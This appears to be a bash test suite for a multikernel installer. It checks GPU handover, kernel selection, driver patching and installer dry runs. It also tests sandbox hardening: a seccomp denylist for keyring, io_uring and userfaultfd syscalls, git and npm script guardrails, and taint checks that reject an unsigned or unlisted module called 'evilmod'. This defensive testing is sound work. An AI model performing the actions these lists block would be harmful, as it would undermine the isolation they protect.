eq "image: no devices, this version"  "$(hfit ram "${MK_CHILD_BUILD_VERSION}" '' '')" fits
eq "image: no devices, a disk"        "$(hfit disk 3 '' '')" fits
hold="$(mk_ramroot_path "${HOST_KERNEL_VERSION:-$(uname -r)}").old"; mkdir -p "$(dirname "${hold}")"; : > "${hold}"
eq "image: a disk with a screen, parts for it" "$(MK_SYSROOT="${H}"; hfit disk 2 '' 0000:01:00.0)" fits
eq "image: a disk with a screen, none"         "$(MK_SYSROOT="${H}"; hfit disk 1 '' 0000:01:00.0)" rebuild
eq "image: an interrupted build is made again" "$(hfit ram "${MK_CHILD_BUILD_VERSION}" '' '')" rebuild
eq "image: that is no matter for a child on a disk" "$(hfit disk "${MK_CHILD_BUILD_VERSION}" '' '')" fits
rm -f "${hold}"
# the child has ended and the first tries to take the screen back fail
hguard() { ( MK_RUN="${W}/guard"; MK_SYSFS="${W}/guardfs"; MK_HANDOVER="${MK_RUN}/handover"; MK_GUARD_TRIES=4 MK_GUARD_PAUSE=0
    mkdir -p "${MK_RUN}" "${MK_SYSFS}/instances/agent"; echo failed > "${MK_SYSFS}/instances/agent/status"; echo m1 > "${MK_RUN}/run-agent"; : > "${MK_HANDOVER}"
    n=0; home=0
    mk_instance_stop() { n=$(( n + 1 )); [ "${n}" -ge 2 ] && rm -r "${MK_SYSFS}/instances/agent"; }
    mk_devices_home() { home=$(( home + 1 )); [ "${home}" -lt "$1" ] || rm -f "${MK_HANDOVER}"; }
    eval "$(declare -f mk_devices_home | sed "s/\"\$1\"/$1/")"
    mk_guard_run agent m1 >/dev/null 2>&1; echo "rc $? stops ${n}" ); }
eq "guard: tries again until the host has its screen" "$(hguard 2)" "rc 0 stops 2"
eq "guard: says so when it cannot"                    "$(hguard 99)" "rc 1 stops 2"
hcan() { ( MK_SYSROOT="${H}"; _R="${H}"; HOST_KERNEL_VERSION=7.0-t; CHILD_KERNEL_PATH=""; mkdir -p "${H}/lib/modules/7.0-t"; echo "${2:-CONFIG_MULTIKERNEL_DISPLAY=y}" > "${H}/lib/modules/7.0-t/config"; CHILD_NVIDIA_BUILT="$1"; modprobe() { echo "${HMOD}"; }; mk_child_can_show 0000:01:00.0 ) >/dev/null 2>&1 && echo yes || echo no; }
echo 0x10de > "${H}/sys/bus/pci/devices/0000:01:00.0/vendor"
eq "a screen without any driver is not given away"  "$(HMOD=nvidiafb hcan '')" no
eq "NVIDIA's driver in the child will do"           "$(HMOD='' hcan 595.1)" yes
eq "the kernel's driver will do"                    "$(HMOD=nouveau hcan '')" yes
eq "not when no driver starts in its children"      "$(HMOD=nouveau hcan 595.1 CONFIG_ACPI_WMI=m)" no
hown() { ( MK_SYSROOT="${H}"; _R="${H}"; HOST_KERNEL_VERSION=7.0-t; echo "$2" > "${H}/lib/modules/7.0-t/config"; echo a > "${W}/own"; echo "$1" > "${W}/host"; CHILD_KERNEL_PATH="${W}/own"; mk_kernel_image() { echo "${W}/host"; }; mk_child_lit 0000:01:00.0 2>&1; echo "rc $?" ) | grep -o 'your own kernel image\|stay dark\|rc .' | xargs; }
eq "an image of the user's own: said, not refused"  "$(hown b CONFIG_ACPI_WMI=m) / $(hown b CONFIG_MULTIKERNEL_DISPLAY=y)" "your own kernel image rc 0 / your own kernel image rc 0"
eq "the same image under another name is judged"    "$(hown a CONFIG_ACPI_WMI=m) / $(hown a CONFIG_MULTIKERNEL_DISPLAY=y)" "stay dark rc 1 / rc 0"
echo 0x1234 > "${H}/sys/bus/pci/devices/0000:01:00.0/vendor"
eq "a virtual machine's card needs no such kernel"  "$(HMOD=bochs hcan '' CONFIG_ACPI_WMI=m)" yes
echo 0x10de > "${H}/sys/bus/pci/devices/0000:01:00.0/vendor"
pdark() { ( _R="${H}"; MK_SYSROOT="${H}"; DET_MK_KERNEL=7.0-t; DET_MK_CONFIG_MISSING=""; HOST_KERNEL_VERSION=7.0-t; done_step() { false; }; CHILD_DEVICES="$1"; echo "$2" > "${H}/lib/modules/7.0-t/config"
    eval "$(sed -n '/^plan_kernel_linkless()/,/^plan_kernel_changes()/p' "${ROOT}/install")"; plan_kernel_use && echo keep || echo build ); }
eq "installer: a kernel that leaves the child's screen dark is built again" "$(pdark 0000:01:00.0 CONFIG_ACPI_WMI=m) $(pdark '' CONFIG_ACPI_WMI=m) $(pdark 0000:01:00.0 CONFIG_MULTIKERNEL_DISPLAY=y)" "build keep keep"
eq "installer: also when the card is named by its short address" "$(pdark 01:00.0 CONFIG_ACPI_WMI=m) $(pdark 01:00.0 CONFIG_MULTIKERNEL_DISPLAY=y)" "build keep"
precheck() { ( _R="${H}"; MK_SYSROOT="${H}"; HOST_KERNEL_VERSION=7.0-t; CHILD_DEVICES="$1"; echo "$2" > "${H}/lib/modules/7.0-t/config"; MK_DRY_RUN="${3:-0}"; T() { :; }; ui_msg() { :; }; unmark() { echo "un$1"; }; done_step() { [ "$1" = kernel ]; }; step_kernel() { echo kernel; HOST_KERNEL_VERSION=7.1-new; }; step_kerf() { echo kerf; }
    eval "$(sed -n '/^plan_devices()/,/^}/p; /^kernel_recheck()/,/^}/p' "${ROOT}/install")"; kernel_recheck; echo "rc $?" ) | xargs; }
eq "installer: a card chosen after the kernel brings the kernel step back" "$(precheck 01:00.0 CONFIG_ACPI_WMI=m)" "unkernel kernel kerf rc 0"
prelate() { ( _R="${H}"; MK_SYSROOT="${H}"; MK_CONF="${W}/pl.conf"; MK_STATE="${W}/pl"; SRC_ROOT="${W}/pl"; TOTAL=12; mkdir -p "${W}/pl/pre-install" "${W}/pl/etc"; HOST_KERNEL_VERSION="" DET_MK_KERNEL="" CHILD_DEVICES="" KERNEL_TRACK=latest KERNEL_PINNED_COMMIT="" KERNEL_SRC=/s KERNEL_BASE_CONFIG=running KERNEL_MENUCONFIG=false MK_DRY_RUN=0 M=" "; T() { :; }
    ui_msg() { :; }; ui_yesno() { :; }; ui_init() { :; }; _ui_auto() { false; }; mk_detect_all() { :; }; mk_detect_load() { DET_MK_KERNEL="${HOST_KERNEL_VERSION}"; }; plan_kernel_version() { :; }; kernel_ask() { [ -z "${HOST_KERNEL_VERSION}" ] || KERNEL_TRACK=pinned; }; plan_kernel_use() { false; }; kernel_changes() { :; }; mk_child_was_outdated() { :; }; step_kerf() { echo kerf; }
    set_conf() { printf -v "$1" '%s' "$2"; }; mark() { M+="$1 "; }; unmark() { local u; for u in "$@"; do M="${M/ ${u} / }"; done; }; done_step() { [[ "${M}" == *" $1 "* ]]; }
    ui_run() { local v=7.1-late o=ACPI_WMI=m; [[ "$*" != *"--track pinned"* ]] || { v=7.0-pin; o=MULTIKERNEL_DISPLAY=y; }; [ "${v}" = 7.0-pin ] || [[ "$*" != *--need-screen* ]] || return 1; mkdir -p "${H}/lib/modules/${v}"; echo "CONFIG_${o}" > "${H}/lib/modules/${v}/config"; echo "${v}" > "${MK_STATE}/built-kernel"; echo "built ${v}$(grep -o ' --need-screen' <<< "$*")"; }
    eval "$(sed -n '/^plan_devices()/,/^}/p; /^step_kernel()/,/^}/p; /^kernel_recheck()/,/^}/p' "${ROOT}/install" | sed 's#\[ -d "/lib/modules/\${kv}" \]#true#')"
    CHILD_ROOT_MODE="${2:-ram}" CHILD_BUILD_VERSION=4; step_kernel; CHILD_DEVICES="$1"; kernel_recheck; echo "with ${HOST_KERNEL_VERSION}${2:+ child ${CHILD_BUILD_VERSION}}" ) 2>&1 | xargs; }
eq "installer: a latest kernel built before the card was chosen is not kept" "$(prelate 01:00.0)" "built 7.1-late built 7.0-pin --need-screen kerf with 7.0-pin"
eq "installer: it is kept when no card is chosen"                            "$(prelate '')" "built 7.1-late with 7.1-late"
eq "installer: a new kernel makes the image in memory outdated, not a system on a disk" "$(prelate '' ram | sed 's/.*child //') $(prelate '' disk | sed 's/.*child //')" "0 4"
eq "installer: not for a kernel that can, no card, or in a dry run" "$(precheck 01:00.0 CONFIG_MULTIKERNEL_DISPLAY=y) $(precheck '' CONFIG_ACPI_WMI=m) $(precheck 01:00.0 CONFIG_ACPI_WMI=m 1)" "rc 0 rc 0 rc 0"
eval "$(printf 'nvirq() { %s; }' "$(sed -n "/sed -i '.*nv_treat_missing_irq/s/\"\${src}.*//p" "${ROOT}/pre-install/install-child-kernel.sh") \"\$1\"")"
printf 'static NvBool nv_treat_missing_irq_as_error(void)\n{\n#if defined(X)\n    return (nv_get_hypervisor_type() != OS_HYPERVISOR_HYPERV);\n#else\n    return NV_TRUE;\n#endif\n}\n\nstatic int other(void)\n{\n    return 1;\n}\n' > "${W}/nv-pci.c"; nvirq "${W}/nv-pci.c"
eq "NVIDIA's driver does without an interrupt line" "$(grep -c 'return NV_FALSE;' "${W}/nv-pci.c") $(grep -c 'return 1;' "${W}/nv-pci.c")" "2 1"
( MK_SYSTEMD_RUN="${W}/sdrun"; mkdir -p "${MK_SYSTEMD_RUN}"; systemctl() { :; }; mk_handover_key on; grep -q 'mkultra stop --all' "${MK_SYSTEMD_RUN}/mkultra-giveback.service" && [ -f "${MK_SYSTEMD_RUN}/ctrl-alt-del.target" ] && mk_handover_key off && [ -z "$(ls "${MK_SYSTEMD_RUN}")" ] ) \
    && ok "Ctrl+Alt+Del on the host gives the screen back, and only then" || bad "handover key"
# platform simple-framebuffer + vtcon unbind/rebind
mkdir -p "${H}/sys/bus/platform/devices/simple-framebuffer.0" "${H}/sys/bus/platform/drivers/simple-framebuffer" "${H}/sys/class/vtconsole/vtcon0" "${H}/sys/class/vtconsole/vtcon1"
ln -sfn "${H}/sys/bus/platform/drivers/simple-framebuffer" "${H}/sys/bus/platform/devices/simple-framebuffer.0/driver"
echo "(S) dummy device" > "${H}/sys/class/vtconsole/vtcon0/name"; echo 1 > "${H}/sys/class/vtconsole/vtcon0/bind"
echo "(M) frame buffer device" > "${H}/sys/class/vtconsole/vtcon1/name"; echo 1 > "${H}/sys/class/vtconsole/vtcon1/bind"
eq "handover: finds platform simple-framebuffer" "$(MK_SYSROOT="${H}"; mk_firmware_screens 0000:01:00.0)" "simple-framebuffer/simple-framebuffer.0"
eq "handover: finds bound framebuffer vtcon only" "$(MK_SYSROOT="${H}"; mk_vtcon_fb_bound)" "vtcon1"
# multi-GPU handover scoping: NVIDIA minor mapping, AMD shared /dev/kfd, and platform framebuffer ownership
(
    mg="${W}/mgpu"
    mkdir -p "${mg}/sys/bus/pci/devices/0000:01:00.0" "${mg}/sys/bus/pci/devices/0000:07:00.0" \
        "${mg}/proc/driver/nvidia/gpus/0000:01:00.0" "${mg}/proc/driver/nvidia/gpus/0000:07:00.0" \
        "${mg}/dev" \
        "${mg}/sys/bus/platform/devices/simple-framebuffer.0" "${mg}/sys/bus/platform/devices/efi-framebuffer.1" \
        "${mg}/sys/bus/platform/drivers/simple-framebuffer" "${mg}/sys/bus/platform/drivers/efi-framebuffer"
    echo 0x030000 > "${mg}/sys/bus/pci/devices/0000:01:00.0/class"; echo 0x10de > "${mg}/sys/bus/pci/devices/0000:01:00.0/vendor"; echo 1 > "${mg}/sys/bus/pci/devices/0000:01:00.0/boot_vga"
    echo 0x030000 > "${mg}/sys/bus/pci/devices/0000:07:00.0/class"; echo 0x10de > "${mg}/sys/bus/pci/devices/0000:07:00.0/vendor"; echo 0 > "${mg}/sys/bus/pci/devices/0000:07:00.0/boot_vga"
    printf 'Device Minor: \t 0\n' > "${mg}/proc/driver/nvidia/gpus/0000:01:00.0/information"
    printf 'Device Minor: \t 1\n' > "${mg}/proc/driver/nvidia/gpus/0000:07:00.0/information"
    : > "${mg}/dev/nvidia0"; : > "${mg}/dev/nvidia1"; : > "${mg}/dev/nvidiactl"; : > "${mg}/dev/nvidia-uvm"; : > "${mg}/dev/kfd"
    ln -sfn "${mg}/sys/bus/platform/drivers/simple-framebuffer" "${mg}/sys/bus/platform/devices/simple-framebuffer.0/driver"
    ln -sfn "${mg}/sys/bus/platform/drivers/efi-framebuffer" "${mg}/sys/bus/platform/devices/efi-framebuffer.1/driver"
    ln -sfn "${mg}/sys/bus/pci/devices/0000:07:00.0" "${mg}/sys/bus/platform/devices/efi-framebuffer.1/supplier:pci:0000:07:00.0"
    MK_SYSROOT="${mg}"
    [ "$(mk_handover_nodes 0000:01:00.0)" = "/dev/nvidia0" ] || exit 1
    [ "$(mk_handover_nodes 0000:07:00.0)" = "/dev/nvidia1" ] || exit 2
    [ "$(mk_firmware_screens 0000:01:00.0)" = "simple-framebuffer/simple-framebuffer.0" ] || exit 3
    [ "$(mk_firmware_screens 0000:07:00.0)" = "efi-framebuffer/efi-framebuffer.1" ] || exit 4
    echo 0x1002 > "${mg}/sys/bus/pci/devices/0000:01:00.0/vendor"
    echo 0x1002 > "${mg}/sys/bus/pci/devices/0000:07:00.0/vendor"
    [ -z "$(mk_handover_nodes 0000:01:00.0)" ] || exit 5
    [ "$(mk_handover_nodes '0000:01:00.0 0000:07:00.0')" = "/dev/kfd" ] || exit 6
) && ok "handover: scopes NVIDIA/AMD nodes and platform framebuffers to selected GPUs" || bad "handover multi-GPU scoping" "$?"
grep -qE "${MK_RE_POOL_LEAK}" <<< "Instance 1 (agent): keeping its PCI devices, a CPU of it is still on" && ok "pool leak regex detects v7.0-mk6 withheld PCI devices" || bad "pool leak PCI regex" ""
grep -q 'CONFIG_MODULE_SIG_HASH' "${ROOT}/pre-install/install-child-kernel.sh" && ! grep -q 'sign-file" sha512' "${ROOT}/pre-install/install-child-kernel.sh" && ok "NVIDIA child modules signed with kernel's CONFIG_MODULE_SIG_HASH" || bad "NVIDIA sign-file hash" ""
# inside.py does not hijack port 11434 when model relay is off; sandbox.py enforces SUSPICIOUS seccomp allowlist + denylist
python3 - "${ROOT}" <<'PY' && ok "child: inside.py relay gating and sandbox.py SUSPICIOUS seccomp/env" || bad "child inside/sandbox checks"
import importlib.util, os, sys, tempfile
root = sys.argv[1]
def load(name, rel):
    spec = importlib.util.spec_from_file_location(name, os.path.join(root, rel))
    mod = importlib.util.module_from_spec(spec); spec.loader.exec_module(mod); return mod
sb = load("sandbox", "child/sandbox.py")
assert sb.SYSCALLS_ALLOW == "@system-service"
for tok in ("@keyring", "io_uring_setup", "io_uring_enter", "io_uring_register", "userfaultfd"):
    assert tok in sb.SYSCALLS, tok
orig_cmd = sb.cmdline
try:
    sb.cmdline = lambda: ["console=mktty0"]
    args_off = sb.nspawn_args(["/bin/bash"], False)
    assert "--system-call-filter=@system-service" in args_off
    assert "--setenv=npm_config_ignore_scripts=true" in args_off
    assert "--setenv=MKULTRA_MODEL_RELAY=1" not in args_off
    sb.cmdline = lambda: ["console=mktty0", "mkultra.model=relay"]
    args_on = sb.nspawn_args(["/bin/bash"], False)
    assert "--setenv=MKULTRA_MODEL_RELAY=1" in args_on
finally:
    sb.cmdline = orig_cmd
ins = load("inside", "child/inside.py")
with tempfile.TemporaryDirectory() as td:
    limit = os.path.join(td, "max_user_namespaces")
    with open(limit, "w", encoding="ascii") as out:
        out.write("0\n")
    os.mkdir(os.path.join(td, "model"))
    ins.LIMIT = limit
    ins.MODEL_SOCKET = os.path.join(td, "model", "model.sock")
    called, execed = [], []
    ins.forward = lambda: called.append(1)
    orig_execvp, orig_argv = ins.os.execvp, ins.sys.argv
    try:
        ins.os.execvp = lambda cmd, argv: execed.append((cmd, list(argv)))
        ins.sys.argv = ["inside.py", "/bin/true", "--ok"]
        os.environ.pop("MKULTRA_MODEL_RELAY", None)
        ins.main()
        assert called == [], called
        assert execed == [("/bin/true", ["/bin/true", "--ok"])], execed
        os.environ["MKULTRA_MODEL_RELAY"] = "1"
        ins.main()
        assert called == [1], called
        assert len(execed) == 2
    finally:
        os.environ.pop("MKULTRA_MODEL_RELAY", None)
        ins.os.execvp, ins.sys.argv = orig_execvp, orig_argv
PY
python3 - "${ROOT}" <<'PY' && ok "child: probe.py verifies io_uring_setup, userfaultfd, and keyctl reject EINVAL/EFAULT" || bad "probe.py seccomp checks"
import contextlib, errno, importlib.util, io, os, sys
spec = importlib.util.spec_from_file_location("probe", os.path.join(sys.argv[1], "child/probe.py"))
pr = importlib.util.module_from_spec(spec); spec.loader.exec_module(pr)
src = open(os.path.join(sys.argv[1], "child/probe.py"), encoding="ascii").read()
for name in ("keyctl", "userfaultfd", "io_uring_setup"):
    assert f'refused("{name}"' in src and "errno.EPERM, errno.ENOSYS)" in src.split(f'refused("{name}"', 1)[1].splitlines()[0], name
def capture(name, code):
    buf = io.StringIO()
    def boom(): raise OSError(code, os.strerror(code))
    with contextlib.redirect_stdout(buf):
        pr.refused(name, boom, errno.EPERM, errno.ENOSYS)
    return buf.getvalue().strip()
assert capture("keyctl", errno.EINVAL).startswith("FAIL keyctl is denied:")
assert capture("io_uring_setup", errno.EFAULT).startswith("FAIL io_uring_setup is denied:")
assert capture("keyctl", errno.EPERM) == "PASS keyctl is denied"
assert capture("io_uring_setup", errno.ENOSYS) == "PASS io_uring_setup is denied"
PY
grep -q 'hooksPath = /dev/null' "${ROOT}/lib/backend.sh" && grep -q 'ignore-scripts=true' "${ROOT}/lib/backend.sh" && ok "sandbox root installs SUSPICIOUS git/npm guardrails" || bad "sandbox git/npm guardrails" ""
grep -q 'mk_vsock_listeners_ok' "${ROOT}/detection/resident-watch.sh" && grep -q 'mk_child_status' "${ROOT}/detection/resident-watch.sh" && grep -q 'AUDIT_GRACE="${CHILD_AUDIT_WAIT:-120}"' "${ROOT}/detection/resident-watch.sh" && grep -q 'now - audit_first_seen' "${ROOT}/detection/resident-watch.sh" && ok "watcher continuously checks host vsock listeners and child sandbox audit with startup grace" || bad "watcher continuous checks" ""
grep -q 'bits \${b}' "${ROOT}/scripts/first-spawn-validate.sh" && grep -q 'allowlisted' "${ROOT}/scripts/first-spawn-validate.sh" && ok "first-spawn-validate reports allowlisted modules and taint bits on exception" || bad "first-spawn-validate exception output" ""
# signed allowlisted out-of-tree host modules (HOST_TAINT_ALLOW_MODULES)
htaint() { (
    local sr="${W}/taint-$1"; mkdir -p "${sr}/proc/sys/kernel" "${sr}/sys/module/module/parameters" "${sr}/sys/module/nvidia"
    echo "$2" > "${sr}/proc/sys/kernel/tainted"
    echo "$3" > "${sr}/sys/module/module/parameters/sig_enforce"
    echo "$4" > "${sr}/sys/module/nvidia/taint"
    [ -z "${6:-}" ] || { mkdir -p "${sr}/sys/module/$6"; echo O > "${sr}/sys/module/$6/taint"; }
    MK_SYSROOT="${sr}" HOST_TAINT_ALLOW_MODULES="$5"
    . "${ROOT}/scripts/lib-hardware.sh"
    assess_host_taint | awk '{print $1}'
); }
eq "taint: bit 12 without allowlist is violation"          "$(htaint a 4096 Y O '')" violation
eq "taint: bit 12 with allowlist but sig_enforce=N fails" "$(htaint b 4096 N O 'nvidia')" violation
eq "taint: bit 12 signed + allowlisted is exception"      "$(htaint c 4096 Y O 'nvidia')" exception
eq "taint: bit 12 + unlisted OOT module is violation"     "$(htaint d 4096 Y O 'nvidia' evilmod)" violation
eq "taint: bit 12 + unsigned (OE) is violation"           "$(htaint e 12288 Y OE 'nvidia')" violation
eq "taint: proprietary (P) is violation"                  "$(htaint f 4097 Y PO 'nvidia')" violation
eq "taint: bit 18 + allowlisted signed bit 12 ok"         "$(htaint g 266240 Y O 'nvidia')" exception
( MK_SYSROOT="${W}/taint-c" MK_CONF=/dev/null HOST_TAINT_ALLOW_MODULES="nvidia" bash "${ROOT}/detection/monitor-module-loading.sh" >/dev/null 2>&1 ) && ok "monitor-module-loading accepts signed allowlisted OOT module" || bad "monitor-module-loading allowlist" ""
( MK_SYSROOT="${W}/taint-d" MK_CONF=/dev/null HOST_TAINT_ALLOW_MODULES="nvidia" bash "${ROOT}/detection/monitor-module-loading.sh" >/dev/null 2>&1 ) && bad "monitor-module-loading unlisted OOT" "" || ok "monitor-module-loading rejects unlisted OOT module"
hmode() { ( unset CHILD_ROOT_MODE CHILD_DISK CHILD_ROOT_DEVICE CHILD_ROOT_UUID CHILD_ROOT_PARTUUID; eval "$1"; mk_config_defaults; echo "${CHILD_ROOT_MODE}" ); }
eq "no disk recorded: in memory"            "$(hmode :)" ram
eq "'disk' without a disk: in memory"       "$(hmode CHILD_ROOT_MODE=disk)" ram
eq "a child on a recorded disk stays there" "$(hmode 'CHILD_ROOT_MODE=disk; CHILD_ROOT_UUID=x')" disk
eq "an old config with a disk stays there"  "$(hmode CHILD_DISK=/dev/disk/by-id/x)" disk
hres() { ( CHILD_SCREEN_WAIT=2; mk_instance_status() { echo active; }; mk_run_mark() { echo m; }; R="$1"; mk_child_status() { printf 'PASS\n%s\n' "${R}"; }; mk_child_wait_screen c m ) >/dev/null 2>&1 && echo on || echo off; }
eq "child screen on"     "$(hres '  screen  on card0-DP-1 (amdgpu)')" on
eq "child screen off"    "$(hres '  screen  off no driver took graphics card 0000:01:00.0')" off
eq "child screen silent" "$(hres '')" off
python3 - "${ROOT}" "${H}" <<'PY' && ok "child: screen.py reads cards and monitors" || bad "child screen.py"
import importlib.util, os, sys
spec = importlib.util.spec_from_file_location("screen", sys.argv[1] + "/child/screen.py"); s = importlib.util.module_from_spec(spec); spec.loader.exec_module(s)
s.SYS = sys.argv[2] + "/sys"; c = "0000:01:00.0"
assert s.cards() == [c] and s.lit() == []
open(f"{s.SYS}/bus/pci/devices/{c}/drm/card0/card0-DP-1/enabled", "w").write("enabled\n"); os.makedirs(s.SYS + "/class/graphics/fb0")
assert s.lit() == ["card0-DP-1 (hostdrv)"], s.lit()
PY

for f in "${ROOT}"/patches/*.patch; do git apply --numstat "${f}" >/dev/null 2>&1 && ok "well-formed: ${f##*/}" || bad "well-formed: ${f##*/}"; done
eq "default kernel track" "$( (unset KERNEL_TRACK; mk_config_defaults; echo "${KERNEL_TRACK}") )" "pinned"

echo "== installer: one page (dry run on the fixture) =="
IN="${W}/inst"; mkdir -p "${IN}"; bash "${ROOT}/tests/make-fixture.sh" "${IN}/fx" >/dev/null
inst() { # NAME ARGS... : answers on stdin, one per line
    local n="$1"; shift; cat > "${IN}/${n}.in"
    local fd=7; [[ " $* " == *" --yes "* ]] && fd=""
    UI_FD="${fd}" MK_SYSROOT="${FX:-${IN}/fx}" MK_STATE="${IN}/${n}/state" MK_ETC="${IN}/${n}/etc" MK_LOG_DIR="${IN}/${n}/log" MK_RUN="${IN}/${n}/run" MKULTRA_CONF="${IN}/${n}/etc/mkultra.conf" \
        bash "${ROOT}/install" --dry-run --plain "$@" 7< "${IN}/${n}.in" > "${IN}/${n}.out" 2>&1; echo "rc $?" >> "${IN}/${n}.out"
}
asked() { grep -c 'choice \[\|Password for\|Continue?\|to continue\|to select' "${IN}/$1.out"; }
modes="$(stat -c '%a %n' "${ROOT}"/*/*.sh)"
for n in osyes osno osall; do mkdir -p "${IN}/${n}/etc"; printf 'CHILD_ROOT_MODE="disk"\nCHILD_DISK="/dev/null"\nCHILD_ROOT_DEVICE="/dev/null"\nCHILD_DISTRO="arch"\nCHILD_CPUS="1-3"\nCHILD_MEMORY="8G"\n' > "${IN}/${n}/etc/mkultra.conf"; chmod 644 "${IN}/${n}/etc/mkultra.conf"; done
mkdir -p "${IN}/fed/etc"; sed 's/"disk"/"ram"/; s/"arch"/"fedora"/; /DISK\|DEVICE/d' "${IN}/osno/etc/mkultra.conf" > "${IN}/fed/etc/mkultra.conf"; chmod 644 "${IN}/fed/etc/mkultra.conf"
mkdir -p "${IN}/late/state"; printf 'plan=done\npackages=done\n' > "${IN}/late/state/install.state"
printf '5\n1\n1\ny\nsecret-pw\nsecret-pw\n' | inst osyes & printf '5\n1\n1\nn\n' | inst osno & { printf '5\n1\n9\n'; yes '' | head -40; } | inst osall & printf '1\nsecret-pw\nsecret-pw\n' | inst fed & printf '' | inst late --all-screens &
# installed before 2026-12-23: a kernel that cannot reach a child, and that time's settings
cp -a "${IN}/fx" "${IN}/fx-old"; echo CONFIG_MULTIKERNEL=y > "${IN}/fx-old/lib/modules/6.18.0-mkultra/config"
mkdir -p "${IN}/old/etc" "${IN}/old/state"; printf 'KERNEL_TRACK="latest"\nKERNEL_PINNED_COMMIT="4bc24ec0b394"\nHOST_KERNEL_VERSION="6.18.0-mkultra"\n' > "${IN}/old/etc/mkultra.conf"; chmod 644 "${IN}/old/etc/mkultra.conf"
printf '%s=done\n' welcome plan packages kernel-use kernel kerf resources devices disk childos security finalize bootentries smoke done > "${IN}/old/state/install.state"
cp -a "${IN}/fx-old" "${IN}/fx-other"; mkdir -p "${IN}/fx-other/lib/modules/6.18.1-mkultra" "${IN}/other/etc" "${IN}/other/state"
printf 'CONFIG_%s\n' MULTIKERNEL=y MKTTY=y MEMORY_HOTPLUG=y MEMORY_HOTREMOVE=y CONTIG_ALLOC=y KEXEC_FILE=y SECURITY_LOCKDOWN_LSM=y MODULE_SIG_ALL=y VSOCKETS=y MULTIKERNEL_VSOCKETS=y > "${IN}/fx-other/lib/modules/6.18.1-mkultra/config"
cp "${IN}/old/state/install.state" "${IN}/other/state/"; { cat "${IN}/old/etc/mkultra.conf" "${IN}/osno/etc/mkultra.conf"; echo 'CHILD_BUILD_VERSION="4"'; } > "${IN}/other/etc/mkultra.conf"; chmod 644 "${IN}/other/etc/mkultra.conf"
printf '2\n1\n' | FX="${IN}/fx-other" inst other &
printf '2\n1\nsecret-pw\nsecret-pw\n' | FX="${IN}/fx-old" inst old &
printf '1\nsecret-pw\nsecret-pw\n' | inst one & printf '2\n3\n1-3\n8G\n\n4\n2\n1\n' | inst change & printf '' | inst auto --yes & printf '9\n' | inst all & printf '6\n1\n1\nsecret-pw\nsecret-pw\n' | inst keepk & wait
while read -r m f; do chmod "${m}" "${f}"; done <<< "${modes}"
eq "installer: the page and the password, nothing else is asked" "$(asked one) $(tail -1 "${IN}/one.out")" "2 rc 0"
grep -q 'would build a minimal' "${IN}/one.out" && grep -q 'building the multikernel kernel' "${IN}/one.out" && grep -q 'One restart is left' "${IN}/one.out" && ok "installer: goes through to the restart" || bad "installer: one page" "$(tail -20 "${IN}/one.out")"
grep -q 'secret-pw' "${IN}/one.out" && bad "installer: password shown" || ok "installer: the password is not shown"
grep -q 'CPUs 1-3, memory 8G' "${IN}/change.out" && grep -q 'none: a busybox shell' "${IN}/change.out" && ! grep -q 'would build a minimal' "${IN}/change.out" && ok "installer: changed lines are used" || bad "installer: change" "$(tail -40 "${IN}/change.out")"
grep -q 'ERASES the child' "${IN}/osyes.out" && grep -q 'would.*debian' "${IN}/osyes.out" && ok "installer: another system for the disk there is gets installed" || bad "installer: os on a disk" "$(tail -30 "${IN}/osyes.out")"
grep -q 'ERASES the child' "${IN}/osno.out" && ! grep -q 'would.*debian' "${IN}/osno.out" && ok "installer: and not without a yes" || bad "installer: os on a disk, no" "$(tail -30 "${IN}/osno.out")"
grep -q 'Step 1 of 12: What was detected' "${IN}/late.out" && grep -q 'Step 3 of 12' "${IN}/late.out" && ok "installer: --all-screens also counts for one that was begun" || bad "installer: late --all-screens" "$(tail "${IN}/late.out")"
eq "installer: after a no the child's system is the old one again" "$(grep -o 'Child runs: *[a-z]*' "${IN}/osno.out" | tail -1 | awk '{print $3}')" arch
osback() { ( eval "$(sed -n '/^plan_os_was()/p; /^plan_os_settled()/p; /^plan_os_check()/p; /^plan_os_back()/,/^}/p' "${ROOT}/install")"; M=" $1 "; done_step() { [[ "${M}" == *" $1 "* ]]; }; unmark() { M="${M/ $1 / }"; }; set_conf() { printf -v "$1" '%s' "$2"; }
    CHILD_DISTRO=debian CHILD_BUILD_VERSION="${2:-0}"; plan_os_back; echo "${CHILD_DISTRO} ${CHILD_BUILD_VERSION}${M}" ); }
eq "installer: the old system and its version come back" "$(osback os-was-arch-4)" "arch 4 "
eq "installer: not after a build without the installer" "$(osback os-was-arch-4 4)" "debian 4 "
printf 'os-was-arch-4=done\nplan=done\n' > "${W}/install.state"; ( MK_STATE="${W}"; mk_child_was_outdated )
eq "installer: nor its version after a new kernel" "$(tr '\n' ' ' < "${W}/install.state")" "os-was-arch-0=done plan=done "
resuser() { ( eval "$(sed -n '/^install_tree()/,/set_conf RESULTS_USER/p' "${ROOT}/install"); }"; MK_CONF="${W}/resuser.conf"; printf '%s\n' "$1" > "${MK_CONF}"; set_conf() { echo "$2"; }; SUDO_USER="$2"; install_tree ); }
eq "installer: who installs gets the results"      "$(resuser 'CHILD_CPUS="1"' ann)" "ann"
eq "installer: an update does not take them over"  "$(resuser 'RESULTS_USER=""' ann)" ""
eq "installer: nor replaces who was set"           "$(resuser 'RESULTS_USER="bob"' ann)" ""
eq "installer: root alone is nobody's account"     "$(resuser 'CHILD_CPUS="1"' root)" ""
eq "installer: nothing to bring back" "$(osback plan)" "debian 0 plan "
grep -q 'Keep the current child disk' "${IN}/osall.out" && grep -q 'pick}" = keep \]; then plan_os_back' "${ROOT}/install" && ! grep -q 'would install a minimal' "${IN}/osall.out" && ok "installer: keeping the disk keeps its system in the settings" || bad "installer: keep the disk" "$(tail -40 "${IN}/osall.out")"
grep -q -- 'fedora' <<< "$(grep 'would' "${IN}/fed.out")" && ! grep -q 'would build.*debian' "${IN}/fed.out" && ok "installer: a missing tool does not lead to another system" || bad "installer: missing tool" "$(tail -30 "${IN}/fed.out")"
eq "installer: --yes asks nothing" "$(asked auto) $(tail -1 "${IN}/auto.out")" "0 rc 0"
grep -q 'Step 1 of 12: What was detected' "${IN}/all.out" && ok "installer: every screen on request" || bad "installer: all screens" "$(tail "${IN}/all.out")"
grep -q 'use the one that is installed (6.18.0-mkultra)' "${IN}/keepk.out" && ! grep -q 'building the multikernel kernel' "${IN}/keepk.out" && ok "installer: keeps an installed kernel when told to" || bad "installer: keep kernel" "$(tail -40 "${IN}/keepk.out")"

